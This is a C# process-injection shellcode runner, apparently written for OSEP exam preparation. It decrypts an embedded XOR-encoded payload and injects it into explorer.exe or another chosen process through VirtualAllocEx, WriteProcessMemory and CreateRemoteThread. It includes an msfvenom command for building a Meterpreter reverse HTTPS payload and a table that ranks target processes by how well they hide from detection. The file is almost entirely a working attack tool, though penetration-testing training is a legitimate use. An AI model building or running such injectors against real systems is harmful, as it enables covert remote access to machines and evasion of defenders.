/*
╔══════════════════════════════════════════════════════════════════════════════╗
║         SHELLCODE RUNNER #3 - Process Injection (CreateRemoteThread)         ║
║                            OSEP Exam Ready                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Description: Injects shellcode into a remote process                        ║
║  Detection:   MEDIUM - Cross-process injection may trigger EDR              ║
║  Use Case:    Inject into legitimate process to blend in                     ║
║  Target:      explorer.exe (default) or specify PID via argument             ║
╚══════════════════════════════════════════════════════════════════════════════╝

COMPILATION:
  Visual Studio:  Build -> Release -> x64
  Command Line:   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:exe /platform:x64 /out:inject.exe inject.cs

USAGE:
  inject.exe                  # Inject into explorer.exe
  inject.exe 1234             # Inject into PID 1234
  inject.exe notepad          # Inject into notepad.exe
*/

using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace ProcessInjection
{
    class Program
    {
        // ============================================================
        // P/INVOKE DECLARATIONS
        // ============================================================
        
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(
            uint processAccess,
            bool bInheritHandle,
            int processId
        );

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(
            IntPtr hProcess,
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            byte[] lpBuffer,
            uint nSize,
            out UIntPtr lpNumberOfBytesWritten
        );

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(
            IntPtr hProcess,
            IntPtr lpThreadAttributes,
            uint dwStackSize,
            IntPtr lpStartAddress,
            IntPtr lpParameter,
            uint dwCreationFlags,
            IntPtr lpThreadId
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll")]
        static extern UInt32 WaitForSingleObject(
            IntPtr hHandle,
            UInt32 dwMilliseconds
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool VirtualProtectEx(
            IntPtr hProcess,
            IntPtr lpAddress,
            UIntPtr dwSize,
            uint flNewProtect,
            out uint lpflOldProtect
        );

        // ============================================================
        // CONSTANTS
        // ============================================================
        
        private const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
        private const uint PROCESS_CREATE_THREAD = 0x0002;
        private const uint PROCESS_QUERY_INFORMATION = 0x0400;
        private const uint PROCESS_VM_OPERATION = 0x0008;
        private const uint PROCESS_VM_WRITE = 0x0020;
        private const uint PROCESS_VM_READ = 0x0010;
        
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint PAGE_READWRITE = 0x04;
        private const uint PAGE_EXECUTE_READ = 0x20;
        private const uint INFINITE = 0xFFFFFFFF;

        // ============================================================
        // XOR KEY FOR DECRYPTION
        // ============================================================
        
        private static byte xorKey = 0xfa;

        // ============================================================
        // ENCRYPTED SHELLCODE - Replace with your encrypted shellcode
        // ============================================================
        
        // msfvenom -p windows/x64/meterpreter/reverse_https LHOST=IP LPORT=443 -f raw -o payload.bin
        // Then XOR encrypt with key 0xfa
        static byte[] encryptedBuf = new byte[510] {
            // PLACEHOLDER - Replace with XOR encrypted shellcode
            0x06,0xb2,0x79,0x1e,0x0a,0x12,0x3a,0xfa,0xfa,0xfa,0xbb,0xab,0xbb,0xaa,
            0xa8,0xab,0xac,0xb2,0xcb,0x28,0x9f,0xb2,0x71,0xa8,0x9a,0xb2,0x71,0xa8,
            0xe2,0xb2,0x71,0xa8,0xda,0xb2,0x71,0x88,0xaa,0xb2,0xf5,0x4d,0xb0,0xb0,
            0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xc6,0x9b,0x86,0xf8,0xd6,0xda,0xbb,
            0x3b,0x33,0xf7,0xbb,0xfb,0x3b,0x18,0x17,0xa8,0xbb,0xab,0xb2,0x71,0xa8,
            0xda,0x71,0xb8,0xc6,0xb2,0xfb,0x2a,0x71,0x7a,0x72,0xfa,0xfa,0xfa,0xb2,
            0x7f,0x3a,0x8e,0x9d,0xb2,0xfb,0x2a,0xaa,0x71,0xb2,0xe2,0xbe,0x71,0xba,
            0xda,0xb3,0xfb,0x2a,0x19,0xac,0xb2,0x05,0x33,0xbb,0x71,0xce,0x72,0xb2,
            0xfb,0x2c,0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xbb,0x3b,0x33,0xf7,0xbb,
            0xfb,0x3b,0xc2,0x1a,0x8f,0x0b,0xb6,0xf9,0xb6,0xde,0xf2,0xbf,0xc3,0x2b,
            0x8f,0x22,0xa2,0xbe,0x71,0xba,0xde,0xb3,0xfb,0x2a,0x9c,0xbb,0x71,0xf6,
            0xb2,0xbe,0x71,0xba,0xe6,0xb3,0xfb,0x2a,0xbb,0x71,0xfe,0x72,0xb2,0xfb,
            0x2a,0xbb,0xa2,0xbb,0xa2,0xa4,0xa3,0xa0,0xbb,0xa2,0xbb,0xa3,0xbb,0xa0,
            0xb2,0x79,0x16,0xda,0xbb,0xa8,0x05,0x1a,0xa2,0xbb,0xa3,0xa0,0xb2,0x71,
            0xe8,0x13,0xad,0x05,0x05,0xa7,0xb3,0x44,0x8d,0x89,0xc8,0xa5,0xc9,0xc8,
            0xfa,0xfa,0xbb,0xac,0xb3,0x73,0x1c,0xb2,0x7b,0x16,0x5a,0xfb,0xfa,0xfa,
            0xb3,0x73,0x1f,0xb3,0x46,0xf8,0xfa,0xfb,0x41,0x3a,0x52,0xd7,0x55,0xbb,
            0xae,0xb3,0x73,0x1e,0xb6,0x73,0x0b,0xb6,0xba,0xb6,0x8d,0xdc,0xfd,0x05,
            0x2f,0xb6,0x73,0x10,0x92,0xfb,0xfb,0xfa,0xfa,0xa3,0xbb,0x40,0xd3,0x91,
            0xfa,0x05,0x2f,0xaa,0xaa,0xb7,0xcb,0x33,0xb7,0xcb,0x3a,0xb2,0x05,0x3a,
            0xb2,0x73,0x28,0xb2,0x05,0x3a,0xb2,0x73,0x3b,0xbb,0x40,0x10,0xf5,0x25,
            0x1a,0x05,0x2f,0xb2,0x73,0x3d,0x90,0xea,0xbb,0xa2,0xb6,0x73,0x18,0xb2,
            0x73,0x03,0xbb,0x40,0x63,0x5f,0x8e,0x9b,0x05,0x2f,0xb2,0x7b,0x3e,0xba,
            0xf8,0xfa,0xfa,0xb3,0x42,0x99,0x97,0x9e,0xfa,0xfa,0xfa,0xfa,0xfa,0xbb,
            0xaa,0xbb,0xaa,0xb2,0x73,0x18,0xad,0xad,0xad,0xb7,0xcb,0x3a,0x90,0xf7,
            0xa3,0xbb,0xaa,0x18,0x06,0x9c,0x3d,0xbe,0xae,0xfb,0xfb,0xb2,0x77,0xbe,
            0xde,0xe2,0x3c,0xfa,0x92,0xb2,0x73,0x1c,0xac,0xaa,0xbb,0xaa,0xbb,0xaa,
            0xbb,0xaa,0xb3,0x05,0x3a,0xbb,0xaa,0xb3,0x05,0x32,0xb7,0x73,0x3b,0xb6,
            0x73,0x3b,0xbb,0x40,0x83,0x36,0xc5,0x7c,0x05,0x2f,0xb2,0xcb,0x28,0xb2,
            0x05,0x30,0x71,0xf4,0xbb,0x40,0xf2,0x7d,0xe7,0x9a,0x05,0x2f,0x41,0x0a,
            0x4f,0x58,0xac,0xbb,0x40,0x5c,0x6f,0x47,0x67,0x05,0x2f,0xb2,0x79,0x3e,
            0xd2,0xc6,0xfc,0x86,0xf0,0x7a,0x01,0x8f,0xff,0x41,0xbd,0xe9,0x88,0x95,
            0x90,0xfa,0xa3,0xbb,0x73,0x20,0x05,0x2f
        };

        // ============================================================
        // XOR DECRYPTION
        // ============================================================
        
        static byte[] DecryptShellcode(byte[] encrypted, byte key)
        {
            byte[] decrypted = new byte[encrypted.Length];
            for (int i = 0; i < encrypted.Length; i++)
            {
                decrypted[i] = (byte)(encrypted[i] ^ key);
            }
            return decrypted;
        }

        // ============================================================
        // FIND TARGET PROCESS
        // ============================================================
        
        static int FindTargetProcess(string processName)
        {
            Process[] processes = Process.GetProcessesByName(processName);
            
            if (processes.Length > 0)
            {
                return processes[0].Id;
            }
            
            return -1;
        }

        // ============================================================
        // MAIN EXECUTION
        // ============================================================
        
        static void Main(string[] args)
        {
            int targetPid = -1;
            string targetProcess = "explorer";  // Default target

            // Parse arguments
            if (args.Length > 0)
            {
                // Check if argument is a PID (number) or process name
                if (int.TryParse(args[0], out targetPid))
                {
                    // Argument is a PID
                    Console.WriteLine($"[*] Using provided PID: {targetPid}");
                }
                else
                {
                    // Argument is a process name
                    targetProcess = args[0].Replace(".exe", "");
                    targetPid = FindTargetProcess(targetProcess);
                }
            }
            else
            {
                // Use default (explorer.exe)
                targetPid = FindTargetProcess(targetProcess);
            }

            if (targetPid == -1)
            {
                Console.WriteLine($"[-] Could not find target process: {targetProcess}");
                return;
            }

            Console.WriteLine($"[*] Target Process: {targetProcess} (PID: {targetPid})");

            // === DECRYPT SHELLCODE ===
            byte[] buf = DecryptShellcode(encryptedBuf, xorKey);
            Console.WriteLine($"[*] Decrypted shellcode: {buf.Length} bytes");

            // === OPEN TARGET PROCESS ===
            IntPtr hProcess = OpenProcess(
                PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | 
                PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                false,
                targetPid
            );

            if (hProcess == IntPtr.Zero)
            {
                Console.WriteLine("[-] Failed to open target process");
                return;
            }
            Console.WriteLine($"[+] Opened process handle: 0x{hProcess.ToInt64():X}");

            // === ALLOCATE MEMORY IN TARGET PROCESS ===
            IntPtr remoteAddr = VirtualAllocEx(
                hProcess,
                IntPtr.Zero,
                (uint)buf.Length,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE  // Start with RW, change to RX later
            );

            if (remoteAddr == IntPtr.Zero)
            {
                Console.WriteLine("[-] Failed to allocate memory in target process");
                CloseHandle(hProcess);
                return;
            }
            Console.WriteLine($"[+] Allocated memory at: 0x{remoteAddr.ToInt64():X}");

            // === WRITE SHELLCODE TO TARGET PROCESS ===
            UIntPtr bytesWritten;
            bool writeResult = WriteProcessMemory(
                hProcess,
                remoteAddr,
                buf,
                (uint)buf.Length,
                out bytesWritten
            );

            if (!writeResult)
            {
                Console.WriteLine("[-] Failed to write shellcode to target process");
                CloseHandle(hProcess);
                return;
            }
            Console.WriteLine($"[+] Wrote {bytesWritten} bytes to target process");

            // === CHANGE MEMORY PROTECTION TO EXECUTABLE ===
            uint oldProtect;
            bool protectResult = VirtualProtectEx(
                hProcess,
                remoteAddr,
                (UIntPtr)buf.Length,
                PAGE_EXECUTE_READ,
                out oldProtect
            );

            if (!protectResult)
            {
                Console.WriteLine("[!] Warning: Could not change memory protection");
            }
            else
            {
                Console.WriteLine("[+] Changed memory protection to PAGE_EXECUTE_READ");
            }

            // === CREATE REMOTE THREAD ===
            IntPtr hThread = CreateRemoteThread(
                hProcess,
                IntPtr.Zero,
                0,
                remoteAddr,
                IntPtr.Zero,
                0,
                IntPtr.Zero
            );

            if (hThread == IntPtr.Zero)
            {
                Console.WriteLine("[-] Failed to create remote thread");
                CloseHandle(hProcess);
                return;
            }
            Console.WriteLine($"[+] Created remote thread: 0x{hThread.ToInt64():X}");
            Console.WriteLine("[+] Injection complete!");

            // === CLEANUP ===
            CloseHandle(hThread);
            CloseHandle(hProcess);
        }
    }
}

/*
╔══════════════════════════════════════════════════════════════════════════════╗
║                        RECOMMENDED TARGETS                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Process         Stealth    Notes                                            ║
║  ─────────────────────────────────────────────────────────────────────────── ║
║  explorer.exe    HIGH       Always running, blends in well                   ║
║  svchost.exe     HIGH       Many instances, hard to notice                   ║
║  RuntimeBroker   MEDIUM     Common on Windows 10/11                          ║
║  notepad.exe     LOW        User might close it                              ║
║  powershell.exe  LOW        May be monitored                                 ║
╚══════════════════════════════════════════════════════════════════════════════╝
*/
